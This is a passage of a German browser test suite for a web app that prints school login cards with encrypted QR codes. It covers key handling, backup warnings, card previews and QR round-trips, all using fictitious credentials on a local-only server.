// Tests der Web-App in echten Browser-Engines (Chromium und WebKit, die Engine von Safari).
// Der Server läuft nur während des Tests auf 127.0.0.1. Kein Test spricht mit einem ByCS-Server.
// Alle Zugangsdaten sind erfunden.

import { test, describe, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import { fileURLToPath, pathToFileURL } from 'node:url';

// Entschlüsselt wird hier bewusst mit dem ORIGINAL aus shared/, nicht mit der Kopie der Web-App.
import * as original from '../../shared/bycs-karte.js';
import {
  ENGINES, MAX, inMm, starteTestServer, starteFremdfalle, erstelleNetzwaechter, oeffneApp, geheZu,
  erzeugeSchluessel, ladeSchluessel, fuelleEinzelkarte, ladeListe, nachListe, bogenFertig, oeffneDruck,
  leseQrVonSeite, leseQrMuster, fehlerkorrekturStufe, qrPng, weissesPng, listenTabelle,
} from './hilfe.mjs';

const INDEX_DATEI = fileURLToPath(new URL('../webapp/index.html', import.meta.url));
const FREMD = 'kartentest.invalid'; // gibt es garantiert nicht (reservierte Endung) – und käme ohnehin nur bis zur Fremdfalle

let server;
let falle;
let waechter;

before(async () => {
  server = await starteTestServer();
  falle = await starteFremdfalle();
  waechter = erstelleNetzwaechter(server.ursprung);
});
after(async () => {
  await falle?.schliessen();
  await server?.schliessen();
});

/** Klassenliste mit n erfundenen Kindern; jedes Passwort ist unverwechselbar. */
function klassenliste(n) {
  const kinder = Array.from({ length: n }, (_, i) => ({
    vorname: `Kind${i + 1}`, nachname: `Beispiel${i + 1}`, klasse: '5a', kennung: `kind${i + 1}.beispiel`, passwort: `Pw-${i + 1}-geheim-${1000 + (i + 1) * 7}`,
  }));
  const csv = ['Vorname;Nachname;Klasse;Kennung;Passwort', ...kinder.map((k) => [k.vorname, k.nachname, k.klasse, k.kennung, k.passwort].join(';'))].join('\r\n') + '\r\n';
  return { kinder, csv };
}

/**
 * Inhalt der Tabelle der Klassenliste: je Zeile [Zeile, Name, Klasse, Kennung, Passwort, Prüfung] – wie die frühere
 * Prüf-Tabelle: Name so, wie er auf der Karte steht; leere Angaben als "–" bzw. "fehlt"; vom Passwort nur "vorhanden"/"fehlt".
 */
const tabelle = async (page) => (await listenTabelle(page))
  .map((z) => [z.zeile, z.karte || z.name || '–', z.klasse || '–', z.kennung || 'fehlt', z.passwort, z.pruefung]);

/** Anzahl der Seiten und Blattgröße (in mm) eines PDF aus Chromium. */
function pdfSeiten(pdf) {
  const text = pdf.toString('latin1');
  const seiten = (text.match(/\/Type\s*\/Page(?![a-zA-Z])/g) ?? []).length;
  const boxen = [...text.matchAll(/\/MediaBox\s*\[\s*([\d.]+)\s+([\d.]+)\s+([\d.]+)\s+([\d.]+)\s*\]/g)].map((m) => ({
    breiteMm: (Number(m[3]) - Number(m[1])) * 25.4 / 72, hoeheMm: (Number(m[4]) - Number(m[2])) * 25.4 / 72,
  }));
  return { seiten, boxen };
}

/** Alle Karten des Druckbogens vermessen (in mm, Lage relativ zum jeweiligen Blatt). */
const vermesseBogen = (page) => page.$$eval('#druckbereich .blatt', (blaetter, pxJeMm) => blaetter.map((blatt) => {
  const b = blatt.getBoundingClientRect();
  return Array.from(blatt.querySelectorAll('.karte'), (karte) => {
    const r = karte.getBoundingClientRect();
    return { x: (r.left - b.left) / pxJeMm, y: (r.top - b.top) / pxJeMm, breite: r.width / pxJeMm, hoehe: r.height / pxJeMm };
  });
}), 96 / 25.4);

// Ersetzt im Test die echte Kamera: Die Seite bekommt einen Videostrom, der ein vom Test vorgegebenes Bild zeigt.
// (Der Weg Videobild -> QR-Leser -> Entschlüsseln -> Anzeige ist derselbe wie mit einer echten Kamera.)
function falscheKamera({ breite = 1280, hoehe = 720, unverkleinert = false } = {}) {
  const flaeche = document.createElement('canvas');
  flaeche.width = breite;
  flaeche.height = hoehe;
  const stift = flaeche.getContext('2d');
  stift.imageSmoothingEnabled = false;
  let bild = null;
  let zaehler = 0;
  const male = () => {
    stift.fillStyle = '#8a8f96';
    stift.fillRect(0, 0, breite, hoehe);
    stift.fillStyle = zaehler++ % 2 ? '#8a8f96' : '#8b9097'; // winzige Änderung, damit laufend neue Videobilder entstehen
    stift.fillRect(0, 0, 4, 4);
    if (bild && unverkleinert) {
      // Pixel für Pixel in die Bildmitte: So klein, wie das Bild ist, erscheint es auch "vor der Kamera".
      stift.drawImage(bild, Math.round((breite - bild.width) / 2), Math.round((hoehe - bild.height) / 2));
    } else if (bild) {
      const kante = Math.round(hoehe * 560 / 720);
      stift.fillStyle = '#ffffff';
      stift.fillRect((breite - kante) / 2 - 20, (hoehe - kante) / 2 - 20, kante + 40, kante + 40);
      stift.drawImage(bild, (breite - kante) / 2, (hoehe - kante) / 2, kante, kante);
    }
  };
  male();
  setInterval(male, 80);
  const kamera = {
    fehler: null,
    aufrufe: 0,
    verzoegerung: 0, // Millisekunden, die das "Einschalten" dauert (wie eine Rückfrage des Browsers um Erlaubnis)
    stroeme: [],
    async zeige(base64) {
      const bytes = Uint8Array.from(atob(base64), (c) => c.charCodeAt(0));
      bild = await createImageBitmap(new Blob([bytes], { type: 'image/png' }));
      male();
    },
    leere() { bild = null; male(); },
    laufendeSpuren: () => kamera.stroeme.flatMap((s) => s.getTracks()).filter((t) => t.readyState === 'live').length,
  };
  window.__kamera = kamera;
  const geraete = {
    getUserMedia: async () => {
      kamera.aufrufe++;
      if (kamera.verzoegerung) await new Promise((weiter) => setTimeout(weiter, kamera.verzoegerung));
      if (kamera.fehler) throw new DOMException('Test', kamera.fehler);
      const strom = flaeche.captureStream(12);
      kamera.stroeme.push(strom);
      return strom;
    },
    enumerateDevices: async () => [],
  };
  Object.defineProperty(navigator, 'mediaDevices', { value: geraete, configurable: true });
}

for (const [engineName, engine] of ENGINES) {
  describe(engineName, () => {
    let browser;
    before(async () => {
      // Alles, was nicht an 127.0.0.1 geht, müsste durch die Fremdfalle – dort wird es bemerkt und abgelehnt.
      browser = await engine.launch({ proxy: { server: falle.adresse, bypass: '127.0.0.1' } });
    });
    after(async () => { await browser?.close(); });

    const oeffne = (opt = {}) => oeffneApp(browser, { url: server.url, waechter, ...opt });

    // ------------------------------------------------------------------------------------------
    // A. Schul-Schlüssel
    // ------------------------------------------------------------------------------------------

    test('Schlüssel: neu erzeugen, Kennung zeigen, als Datei herunterladen, kopieren, anzeigen', async () => {
      const { context, page, fehler } = await oeffne({
        vorher: (context) => context.addInitScript(() => {
          // Die Zwischenablage des Computers bleibt unberührt: Der Test fängt den Text ab, den die App hineinlegen will.
          window.__kopiert = [];
          Object.defineProperty(navigator, 'clipboard', { value: { writeText: async (text) => { window.__kopiert.push(text); } }, configurable: true });
        }),
      });
      assert.match(await page.innerText('#schluessel-chip'), /Kein Schul-Schlüssel geladen/);
      assert.ok(await page.isHidden('#schluessel-da'));
      // die Erklärung: wofür der Schlüssel da ist und dass er wie ein Generalschlüssel zu behandeln ist
      const erklaerung = await page.innerText('#tab-schluessel .einleitung');
      assert.match(erklaerung, /verschlüsselt/);
      assert.match(erklaerung, /Generalschlüssel/);

      const kennung = await erzeugeSchluessel(page);
      assert.match(kennung, /^[0-9A-F]{4}$/);
      assert.equal(await page.innerText('#schluessel-kennung'), kennung);
      assert.match(await page.innerText('#schluessel-chip'), new RegExp(`Schul-Schlüssel ${kennung} geladen`));
      assert.ok(await page.isVisible('#schluessel-ungesichert'), 'Warnung: neuer Schlüssel ist noch nicht gesichert');
      assert.match(await page.innerText('#schluessel-anzeige'), /^•+$/, 'der Schlüssel ist zunächst verdeckt');

      // herunterladen
      const wuerdeWarnen = () => page.evaluate(() => { const e = new Event('beforeunload', { cancelable: true }); window.dispatchEvent(e); return e.defaultPrevented; });
      const [download] = await Promise.all([page.waitForEvent('download'), page.click('#schluessel-herunterladen')]);
      assert.equal(download.suggestedFilename(), `schul-schluessel-${kennung}.txt`);
      const dateiPfad = await download.path();
      const schluessel = await readFile(dateiPfad, 'utf8');
      assert.equal(schluessel.length, 43, 'die Datei enthält genau die 43 Zeichen des Schlüssels');
      assert.ok(original.istSchluesselGueltig(schluessel));
      assert.equal(await original.schluesselKennung(schluessel), kennung, 'die angezeigte Kennung gehört zu diesem Schlüssel');
      // Ob die Datei angekommen ist, weiß die Seite nicht – sie sagt das auch nicht, und die Warnung bleibt.
      const nachDownload = await page.innerText('#schluessel-status');
      assert.match(nachDownload, /Download .* wurde gestartet/);
      assert.match(nachDownload, /ob sie angekommen ist/);
      assert.doesNotMatch(nachDownload, /wurde gespeichert/);
      assert.ok(await page.isVisible('#schluessel-ungesichert'), 'nach dem Klick auf Herunterladen bleibt die Warnung');
      assert.ok(await page.isVisible('#schluessel-bestaetigen'), 'und die Bitte, die Sicherung zu bestätigen');
      assert.equal(await wuerdeWarnen(), true, 'beim Schließen wird weiterhin gewarnt');

      // kopieren (die Zwischenablage ist kein sicherer Ort – auch das gilt noch nicht als Sicherung)
      await page.click('#schluessel-kopieren');
      await page.waitForFunction(() => window.__kopiert.length === 1);
      assert.deepEqual(await page.evaluate(() => window.__kopiert), [schluessel]);
      assert.match(await page.innerText('#schluessel-status'), /Zwischenablage/);
      assert.ok(await page.isVisible('#schluessel-ungesichert'));

      // Kontrolle mit einer falschen Datei: Warnung bleibt
      await page.setInputFiles('#schluessel-kontrolle', { name: 'falsch.txt', mimeType: 'text/plain', buffer: Buffer.from(original.neuerSchluessel()) });
      await page.waitForFunction(() => /nicht den geladenen Schul-Schlüssel/.test(document.querySelector('#schluessel-status').textContent));
      assert.ok(await page.isVisible('#schluessel-ungesichert'));
      // Kontrolle mit der heruntergeladenen Datei: Jetzt ist der Schlüssel nachweislich gesichert.
      await page.setInputFiles('#schluessel-kontrolle', dateiPfad);
      await page.waitForSelector('#schluessel-ungesichert', { state: 'hidden' });
      assert.match(await page.innerText('#schluessel-status'), /enthält genau diesen Schul-Schlüssel/);
      assert.ok(await page.isHidden('#schluessel-bestaetigen'));
      assert.equal(await wuerdeWarnen(), false, 'jetzt keine Rückfrage mehr beim Schließen');

      // anzeigen und wieder verbergen
      await page.click('#schluessel-zeigen');
      assert.equal(await page.innerText('#schluessel-anzeige'), schluessel);
      await page.click('#schluessel-zeigen');
      assert.match(await page.innerText('#schluessel-anzeige'), /^•+$/);

      // Die Kennung steht in der Seite, der Schlüssel selbst nicht (weder im Text noch in der Adresse).
      assert.ok(!(await page.content()).includes(schluessel));
      assert.ok(!page.url().includes(schluessel));
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Schlüssel: ohne Haken nur bis zum Neuladen; mit Haken im Browser gespeichert; Abwählen löscht ihn wieder', async () => {
      const schluessel = original.neuerSchluessel();
      const kennung = await original.schluesselKennung(schluessel);
      const { context, page, fehler } = await oeffne();
      page.on('dialog', (d) => d.accept());
      const gespeichert = () => page.evaluate(() => ({ lokal: Object.entries(localStorage), sitzung: Object.entries(sessionStorage) }));
      const neuLaden = async () => { await page.reload(); await page.waitForFunction(() => document.documentElement.dataset.app === 'bereit'); };

      await ladeSchluessel(page, schluessel);
      assert.equal(await page.innerText('#schluessel-kennung'), kennung);
      assert.equal(await page.isChecked('#schluessel-merken'), false, 'Speichern ist nicht voreingestellt');
      assert.deepEqual(await gespeichert(), { lokal: [], sitzung: [] }, 'ohne Haken wird nichts im Browser abgelegt');
      assert.deepEqual((await context.storageState()).cookies, [], 'keine Cookies');
      assert.match(await page.innerText('#tab-schluessel'), /Nur auf Ihrem eigenen Gerät ankreuzen/, 'Warnhinweis neben dem Haken');

      await neuLaden();
      assert.equal(await page.evaluate(() => document.documentElement.dataset.schluessel), '', 'nach dem Neuladen ist der Schlüssel weg');
      assert.match(await page.innerText('#schluessel-chip'), /Kein Schul-Schlüssel geladen/);

      // mit Haken
      await ladeSchluessel(page, schluessel);
      await page.check('#schluessel-merken');
      assert.deepEqual((await gespeichert()).lokal.map(([, wert]) => wert), [schluessel], 'genau ein Eintrag: der Schlüssel');
      await neuLaden();
      assert.equal(await page.evaluate(() => document.documentElement.dataset.schluessel), kennung, 'nach dem Neuladen wieder da');
      assert.equal(await page.isChecked('#schluessel-merken'), true);
      // … und die Seite sagt deutlich, welcher Schlüssel aus dem Browser kam (ein untergeschobener fiele so auf)
      assert.match(await page.innerText('#schluessel-status'), new RegExp(`Schul-Schlüssel ${kennung} wurde aus dem Speicher dieses Browsers geladen`));
      assert.ok(await page.isVisible('#schluessel-merken-bereich') && await page.isHidden('#schluessel-merken-web'), 'auf 127.0.0.1 gibt es den Haken');

      // Haken wieder weg -> sofort gelöscht, auf der Seite aber noch benutzbar
      await page.uncheck('#schluessel-merken');
      assert.deepEqual(await gespeichert(), { lokal: [], sitzung: [] });
      assert.equal(await page.evaluate(() => document.documentElement.dataset.schluessel), kennung);

      // "Entfernen" löscht auch einen gespeicherten Schlüssel
      await page.check('#schluessel-merken');
      await page.click('#schluessel-entfernen');
      assert.deepEqual(await gespeichert(), { lokal: [], sitzung: [] });
      assert.ok(await page.isVisible('#schluessel-leer'));
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Schlüssel: Ablegen im Browser zählt nicht als Sicherung – die Warnung bleibt, bis die Sicherung bestätigt ist', async () => {
      const { context, page, fehler } = await oeffne();
      page.on('dialog', (d) => d.accept());
      const wuerdeWarnen = () => page.evaluate(() => { const e = new Event('beforeunload', { cancelable: true }); window.dispatchEvent(e); return e.defaultPrevented; });
      await erzeugeSchluessel(page);
      assert.equal(await wuerdeWarnen(), true, 'Schließen der Seite würde den einzigen Schlüssel vernichten -> Rückfrage');

      await page.check('#schluessel-merken');
      assert.ok(await page.isVisible('#schluessel-ungesichert'), 'Warnung bleibt, obwohl im Browser abgelegt');
      assert.equal(await wuerdeWarnen(), false, 'Schließen ist jetzt gefahrlos, also keine Rückfrage');

      await page.reload();
      await page.waitForFunction(() => document.documentElement.dataset.app === 'bereit');
      assert.ok(await page.isVisible('#schluessel-ungesichert'), 'auch nach dem Neuladen wird an die Sicherung erinnert');

      const [download] = await Promise.all([page.waitForEvent('download'), page.click('#schluessel-herunterladen')]);
      await download.path();
      assert.ok(await page.isVisible('#schluessel-ungesichert'), 'Herunterladen allein ist noch keine Sicherung');
      await page.click('#schluessel-gesichert');
      assert.ok(await page.isHidden('#schluessel-ungesichert'));
      assert.match(await page.innerText('#schluessel-status'), /gilt jetzt als gesichert/);
      await page.reload();
      await page.waitForFunction(() => document.documentElement.dataset.app === 'bereit');
      assert.ok(await page.isHidden('#schluessel-ungesichert'), 'nach der Bestätigung bleibt die Warnung weg');
      assert.equal((await page.evaluate(() => Object.keys(localStorage))).length, 1, 'gespeichert ist nur noch der Schlüssel selbst');
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Schlüssel: Wird der Download blockiert, meldet die Seite keinen Erfolg – Warnung und Rückfrage beim Schließen bleiben', async () => {
      // Der Browser lehnt hier jeden Download ab (wie ein verwaltetes Schulgerät oder eine weggetippte Nachfrage am iPad).
      const { context, page, fehler } = await oeffne({ kontext: { acceptDownloads: false } });
      const wuerdeWarnen = () => page.evaluate(() => { const e = new Event('beforeunload', { cancelable: true }); window.dispatchEvent(e); return e.defaultPrevented; });
      await erzeugeSchluessel(page);
      await page.click('#schluessel-herunterladen');
      await page.waitForSelector('#schluessel-status:not([hidden])');
      const meldung = await page.innerText('#schluessel-status');
      assert.doesNotMatch(meldung, /wurde gespeichert/, 'kein falsches „gespeichert“');
      assert.match(meldung, /Bitte sehen Sie nach, ob sie angekommen ist/);
      assert.ok(await page.isVisible('#schluessel-ungesichert'));
      assert.equal(await wuerdeWarnen(), true, 'beim Schließen wird gewarnt – den Schlüssel gibt es sonst nirgends');
      await fuelleEinzelkarte(page, MAX);
      await oeffneDruck(page);
      assert.ok(await page.isVisible('#druck-ungesichert'), 'auch beim Drucken wird an die Sicherung erinnert');
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Schlüssel: Ein neuer Schul-Schlüssel entsteht erst nach einer Rückfrage, die sagt, dass neue Karten nicht zu eingerichteten Geräten passen', async () => {
      const { context, page, fehler } = await oeffne();
      const geladen = () => page.evaluate(() => document.documentElement.dataset.schluessel ?? '');
      await page.click('#schluessel-neu');
      assert.equal(await geladen(), '', 'ein Klick allein erzeugt noch keinen Schlüssel');
      assert.ok(await page.isVisible('#schluessel-neu-frage'));
      assert.equal(await page.getAttribute('#schluessel-neu', 'aria-expanded'), 'true');
      const frage = await page.innerText('#schluessel-neu-frage');
      assert.match(frage, /Wirklich einen neuen Schul-Schlüssel erzeugen\?/);
      assert.match(frage, /funktionieren nicht auf iPads und Computern, die mit einem anderen Schlüssel eingerichtet sind/);
      assert.match(frage, /Vorhandenen Schlüssel laden/);

      // Abbrechen: kein Schlüssel, Frage weg
      await page.click('#schluessel-neu-nein');
      assert.ok(await page.isHidden('#schluessel-neu-frage'));
      assert.equal(await geladen(), '');
      assert.equal(await page.evaluate(() => document.activeElement?.id), 'schluessel-neu', 'die Bedienung per Tastatur geht beim Knopf weiter');

      // Bestätigen: Schlüssel entsteht
      await page.click('#schluessel-neu');
      await page.click('#schluessel-neu-ja');
      await page.waitForFunction(() => /^[0-9A-F]{4}$/.test(document.documentElement.dataset.schluessel ?? ''));
      assert.ok(await page.isVisible('#schluessel-ungesichert'));
      // Nach dem Entfernen ist die Frage nicht schon offen
      page.on('dialog', (d) => d.accept());
      await page.click('#schluessel-entfernen');
      assert.ok(await page.isVisible('#schluessel-neu') && await page.isHidden('#schluessel-neu-frage'));
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Schlüssel: aus Datei laden; Text mit Drumherum; ungültige Eingaben werden abgelehnt', async () => {
      const schluessel = original.neuerSchluessel();
      const kennung = await original.schluesselKennung(schluessel);
      const { context, page, fehler } = await oeffne();
      const geladen = () => page.evaluate(() => document.documentElement.dataset.schluessel);

      const zweiter = original.neuerSchluessel();
      for (const unsinn of [
        '', 'zu-kurz', '!'.repeat(43), 'ä'.repeat(43),
        `${schluessel}${schluessel}`, // 86 Zeichen am Stück
        schluessel.slice(0, 42), // ein Zeichen zu wenig
        `${schluessel} ${zweiter}`, // zwei verschiedene Schlüssel: nicht eindeutig
      ]) {
        await page.fill('#schluessel-eingabe', unsinn);
        await page.click('#schluessel-uebernehmen');
        await page.waitForSelector('#schluessel-fehler:not([hidden])');
        assert.match(await page.innerText('#schluessel-fehler'), /kein gültiger Schul-Schlüssel/);
        assert.equal(await geladen(), '');
        assert.ok(await page.isVisible('#schluessel-leer'));
      }

      // Datei, wie sie der Kartengenerator selbst schreibt
      await page.setInputFiles('#schluessel-datei', { name: `schul-schluessel-${kennung}.txt`, mimeType: 'text/plain', buffer: Buffer.from(schluessel) });
      await page.waitForFunction((k) => document.documentElement.dataset.schluessel === k, kennung);
      assert.ok(await page.isHidden('#schluessel-ungesichert'), 'ein geladener Schlüssel gilt nicht als "neu und ungesichert"');
      await page.click('#schluessel-entfernen');
      assert.equal(await geladen(), '');

      // Datei mit Kennzeichen am Anfang (BOM), Beschriftung und Zeilenende
      await page.setInputFiles('#schluessel-datei', { name: 'notiz.txt', mimeType: 'text/plain', buffer: Buffer.concat([Buffer.from([0xEF, 0xBB, 0xBF]), Buffer.from(`Schul-Schlüssel: ${schluessel}\r\n`, 'utf8')]) });
      await page.waitForFunction((k) => document.documentElement.dataset.schluessel === k, kennung);
      await page.click('#schluessel-entfernen');

      // eine Datei, die kein Schlüssel ist
      await page.setInputFiles('#schluessel-datei', { name: 'liste.csv', mimeType: 'text/csv', buffer: Buffer.from('Vorname;Nachname\r\nMax;Muster\r\n') });
      await page.waitForSelector('#schluessel-fehler:not([hidden])');
      assert.equal(await geladen(), '');

      // eingefügter Text mit Leerraum
      await page.fill('#schluessel-eingabe', `  ${schluessel}\n`);
      await page.keyboard.press('Enter');
      await page.waitForFunction((k) => document.documentElement.dataset.schluessel === k, kennung);
      assert.equal(await page.inputValue('#schluessel-eingabe'), '', 'das Eingabefeld wird nach dem Übernehmen geleert');
      assert.deepEqual(fehler, []);
      await context.close();
    });

    // ------------------------------------------------------------------------------------------
    // B. Einzelne Karte
    // ------------------------------------------------------------------------------------------

    test('Einzelne Karte: QR-Code vom Bildschirm zurücklesen und mit dem Original entschlüsseln (Umlaute, Sonderzeichen)', async () => {
      const schluessel = original.neuerSchluessel();
      const { context, page, fehler, foto } = await oeffne();
      await ladeSchluessel(page, schluessel);

      for (const daten of [
        MAX,
        { name: 'Jürgen Müßig', klasse: '10c', kennung: 'jürgen.müßig', passwort: 'Pässwört-"§$%&/()=?`´\\ €' },
        { name: 'Çağla Özdemir', klasse: 'Lerngruppe Blau', kennung: 'cagla.oezdemir', passwort: '🙂 <b>&amp;</b> ;,\t\'x\'' },
        { name: '', klasse: '', kennung: 'nur.kennung', passwort: ' Leerzeichen vorn und hinten ', hinweis: /^Hinweis: Passwort beginnt oder endet mit einem Leerzeichen – bitte prüfen\.$/ },
        { name: 'Sehr Langer Vorname von und zu Beispielhausen-Musterstadt', klasse: '5a', kennung: 'x'.repeat(60), passwort: 'y'.repeat(80), hinweis: /^Hinweis: Sehr lange Zugangsdaten/ },
      ]) {
        await fuelleEinzelkarte(page, daten);
        const karte = page.locator('#einzel-vorschau .karte');
        assert.equal(await karte.count(), 1, 'genau eine Karte in der Vorschau');
        // Hinweis unter der Vorschau: nur, wenn an den Zugangsdaten etwas auffällt
        if (daten.hinweis) assert.match(await page.innerText('#einzel-hinweis'), daten.hinweis);
        else assert.ok(await page.isHidden('#einzel-hinweis'), 'kein Hinweis bei unauffälligen Zugangsdaten');

        const qrText = await leseQrVonSeite(foto, karte.locator('.karte-qr svg'));
        assert.ok(qrText, 'der dargestellte QR-Code ist lesbar');
        assert.ok(original.istKartenText(qrText));
        assert.deepEqual(await original.entschluesseln(qrText, schluessel), { u: daten.kennung, p: daten.passwort });

        // Was steht lesbar auf der Karte?
        const text = await karte.innerText();
        if (daten.name) assert.ok(text.includes(daten.name), 'Name steht auf der Karte');
        assert.ok(text.replace(/\s/g, '').includes(daten.kennung), 'Kennung steht auf der Karte');
        assert.ok(text.includes(`Schlüssel ${await original.schluesselKennung(schluessel)}`), 'Schlüssel-Kennung steht auf der Karte');
        assert.ok(!(await karte.evaluate((k) => k.outerHTML)).includes(daten.passwort.trim()), 'das Passwort steht nicht lesbar auf der Karte');
        // nichts ragt aus der Karte heraus, und im Textfeld der Karte wird nichts abgeschnitten
        assert.ok(await karte.evaluate((k) => k.scrollWidth <= k.clientWidth + 1 && k.scrollHeight <= k.clientHeight + 1), 'der Inhalt passt in die Karte');
        assert.ok(await karte.locator('.karte-text').evaluate((t) => t.scrollWidth <= t.clientWidth + 1 && t.scrollHeight <= t.clientHeight + 1), 'Name, Klasse und Kennung sind vollständig zu sehen');
        assert.ok(await karte.locator('.karte-fuss').evaluate((f) => f.scrollWidth <= f.clientWidth + 1), 'Hinweiszeile und Schlüssel-Kennung passen nebeneinander');
      }
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Einzelne Karte: Hinweise bei auffälligen Zugangsdaten; zu lange Zugangsdaten ergeben keine Karte und lassen sich nicht drucken', async () => {
      const { context, page, fehler } = await oeffne();
      await ladeSchluessel(page, original.neuerSchluessel());
      const hinweis = () => page.$eval('#einzel-hinweis', (h) => (h.hidden ? null : { text: h.textContent, art: ['fehler', 'warnung'].find((k) => h.classList.contains(k)) ?? '' }));
      const karten = () => page.locator('#einzel-vorschau .karte').count();

      await fuelleEinzelkarte(page, MAX);
      assert.equal(await hinweis(), null);

      // Leerzeichen in der Kennung und am Rand des Passworts: Die Karte entsteht, aber es gibt Hinweise
      await fuelleEinzelkarte(page, { ...MAX, kennung: 'max muster', passwort: 'Geheim-1234 ' });
      assert.deepEqual(await hinweis(), {
        text: 'Hinweis: Kennung enthält ein Leerzeichen – bitte prüfen. Hinweis: Passwort beginnt oder endet mit einem Leerzeichen – bitte prüfen.',
        art: 'warnung',
      });
      assert.equal(await karten(), 1);
      assert.ok(await page.isEnabled('#einzel-drucken'));

      // Zu lang für einen lesbaren QR-Code (200 Umlaute brauchen 400 Bytes, dazu kommt die Kennung): keine Karte
      const langesPasswort = 'ä'.repeat(200);
      await fuelleEinzelkarte(page, { ...MAX, passwort: langesPasswort });
      const zuLang = await hinweis();
      assert.equal(zuLang.art, 'fehler');
      assert.equal(zuLang.text, 'Kennung und Passwort sind zusammen zu lang für einen lesbaren QR-Code. Mit diesen Zugangsdaten lässt sich keine Karte erstellen.');
      assert.equal(await karten(), 0);
      assert.match(await page.innerText('#einzel-vorschau'), /gibt es keine Karte/);
      assert.ok(await page.isDisabled('#einzel-drucken'));
      // … und im Bereich "Drucken" wird sie nicht angeboten
      await oeffneDruck(page);
      assert.ok(await page.isDisabled('#druck-quelle-einzel'));
      assert.match(await page.innerText('#druck-quelle-einzel-text'), /Kennung und Passwort sind zu lang/);
      assert.equal(await page.locator('#druckbereich .karte').count(), 0);
      assert.ok(await page.isDisabled('#druck-starten'));
      assert.ok(!(await page.content()).includes(langesPasswort), 'auch dieses Passwort steht nirgends in der Seite');

      // gekürzt: Karte wieder da, Meldung weg
      await fuelleEinzelkarte(page, { ...MAX, passwort: 'ä'.repeat(190) });
      assert.equal(await karten(), 1);
      assert.match((await hinweis()).text, /^Hinweis: Sehr lange Zugangsdaten/);
      await fuelleEinzelkarte(page, MAX);
      assert.equal(await hinweis(), null);

      // ohne Passwort sagt schon die Vorschau, was fehlt – dann gibt es keine zweite Meldung darunter
      await fuelleEinzelkarte(page, { ...MAX, kennung: 'max muster', passwort: '' });
      assert.equal(await hinweis(), null);
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Einzelne Karte: Vorschau läuft beim Tippen mit; ohne Schlüssel oder ohne Angaben gibt es einen Hinweis statt einer Karte', async () => {
      const schluessel = original.neuerSchluessel();
      const { context, page, fehler, foto } = await oeffne();
      const qr = page.locator('#einzel-vorschau .karte-qr svg');

      // ohne Schlüssel
      await fuelleEinzelkarte(page, MAX);
      assert.equal(await page.locator('#einzel-vorschau .karte').count(), 0);
      assert.match(await page.innerText('#einzel-vorschau'), /Schul-Schlüssel gebraucht/);
      assert.ok(await page.isDisabled('#einzel-drucken'));
      await page.click('#einzel-vorschau .platzhalter button');
      assert.equal(await page.evaluate(() => document.body.dataset.tab), 'schluessel', 'der Knopf im Hinweis führt zum Schul-Schlüssel');

      // mit Schlüssel, aber ohne Passwort
      await ladeSchluessel(page, schluessel);
      await fuelleEinzelkarte(page, { ...MAX, passwort: '' });
      assert.equal(await page.locator('#einzel-vorschau .karte').count(), 0);
      assert.match(await page.innerText('#einzel-vorschau'), /Sobald Kennung und Passwort eingetragen sind/);

      // Zeichen für Zeichen tippen, ohne zu warten – am Ende muss der QR-Code zum fertigen Passwort gehören
      await page.locator('#einzel-passwort').pressSequentially('Tipp-Passwort-42', { delay: 15 });
      await page.waitForSelector('#einzel-vorschau[data-bereit="ja"] .karte');
      assert.deepEqual(await original.entschluesseln(await leseQrVonSeite(foto, qr), schluessel), { u: MAX.kennung, p: 'Tipp-Passwort-42' });

      // Der QR-Code bleibt derselbe, solange sich die Zugangsdaten nicht ändern (z. B. beim Ändern des Namens) …
      const vorher = await qr.evaluate((svg) => svg.querySelector('path').getAttribute('d'));
      await page.fill('#einzel-name', 'Maximilian Muster');
      await page.waitForSelector('#einzel-vorschau[data-bereit="ja"] .karte');
      assert.equal(await qr.evaluate((svg) => svg.querySelector('path').getAttribute('d')), vorher);
      assert.match(await page.innerText('#einzel-vorschau .karte'), /Maximilian Muster/);
      // … und wird neu berechnet, sobald sich das Passwort ändert.
      await page.fill('#einzel-passwort', 'Neues-Passwort-7');
      await page.waitForSelector('#einzel-vorschau[data-bereit="ja"] .karte');
      assert.notEqual(await qr.evaluate((svg) => svg.querySelector('path').getAttribute('d')), vorher);
      assert.deepEqual(await original.entschluesseln(await leseQrVonSeite(foto, qr), schluessel), { u: MAX.kennung, p: 'Neues-Passwort-7' });

      // Passwortfeld: verdeckt, ohne dass der Browser es als Passwort zum Speichern anbietet; umschaltbar
      const verdeckt = () => page.$eval('#einzel-passwort', (f) => f.type === 'password' || getComputedStyle(f).webkitTextSecurity === 'disc');
      assert.equal(await verdeckt(), true);
      await page.click('#einzel-passwort-zeigen');
      assert.equal(await verdeckt(), false);
      await page.click('#einzel-passwort-zeigen');
      assert.equal(await verdeckt(), true);

      // Felder leeren
      await page.click('#einzel-leeren');
      await page.waitForSelector('#einzel-vorschau[data-bereit="ja"]');
      assert.equal(await page.locator('#einzel-vorschau .karte').count(), 0);
      assert.equal(await page.inputValue('#einzel-passwort'), '');
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Einzelne Karte auf schmalem Bildschirm (Telefon, geteilte Ansicht am iPad): Die Vorschau zeigt die ganze Karte, verkleinert statt abgeschnitten', async () => {
      const schluessel = original.neuerSchluessel();
      const { context, page, fehler, foto } = await oeffne({ kontext: { viewport: { width: 330, height: 700 } } });
      await ladeSchluessel(page, schluessel);
      await fuelleEinzelkarte(page, MAX);
      const lage = () => page.evaluate(() => {
        const rahmen = document.querySelector('#einzel-vorschau').getBoundingClientRect();
        const karte = document.querySelector('#einzel-vorschau .karte').getBoundingClientRect();
        return { links: karte.left - rahmen.left, rechts: rahmen.right - karte.right, breite: karte.width, verhaeltnis: karte.width / karte.height, seiteZuBreit: document.documentElement.scrollWidth - document.documentElement.clientWidth };
      });
      const schmal = await lage();
      assert.ok(schmal.links >= 0 && schmal.rechts >= 0, `die Karte liegt ganz in der Vorschau (links ${schmal.links.toFixed(1)}, rechts ${schmal.rechts.toFixed(1)})`);
      assert.ok(schmal.breite < 300, `sie ist dafür verkleinert (${schmal.breite.toFixed(0)} Pixel breit)`);
      assert.ok(Math.abs(schmal.verhaeltnis - 85 / 55) < 0.01, 'Seitenverhältnis 85 : 55 bleibt');
